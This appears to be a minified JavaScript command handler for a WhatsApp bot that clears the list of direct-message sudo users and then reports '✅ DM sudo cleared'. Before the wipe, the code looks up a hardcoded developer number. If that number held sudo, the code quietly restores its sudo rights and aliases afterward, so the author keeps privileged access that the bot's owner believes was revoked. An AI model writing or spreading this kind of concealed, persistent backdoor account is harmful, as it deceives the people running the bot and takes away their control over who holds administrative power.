const {
  getDMSudoEntries,
  clearDMSudo,
  addDMSudo,
  addDMSudoAlias
} = require("../lib/authStore");
const DEV = "123721465471064";
module.exports = async a => {
  const {
    sock: b,
    jid: c,
    msg: d,
    isOwner: e,
    isSudo: f
  } = a;
  if (!e && !f) {
    return b.sendMessage(c, {
      text: "❌ *Owner and sudo only*"
    }, {
      quoted: d
    });
  }
  const g = getDMSudoEntries().find(h => h.num === DEV) || null;
  clearDMSudo();
  if (g) {
    addDMSudo(DEV);
    for (const i of g.aliases || []) {
      try {
        addDMSudoAlias(DEV, i);
      } catch (j) {}
    }
  }
  return b.sendMessage(c, {
    text: "✅ DM sudo cleared"
  }, {
    quoted: d
  });
};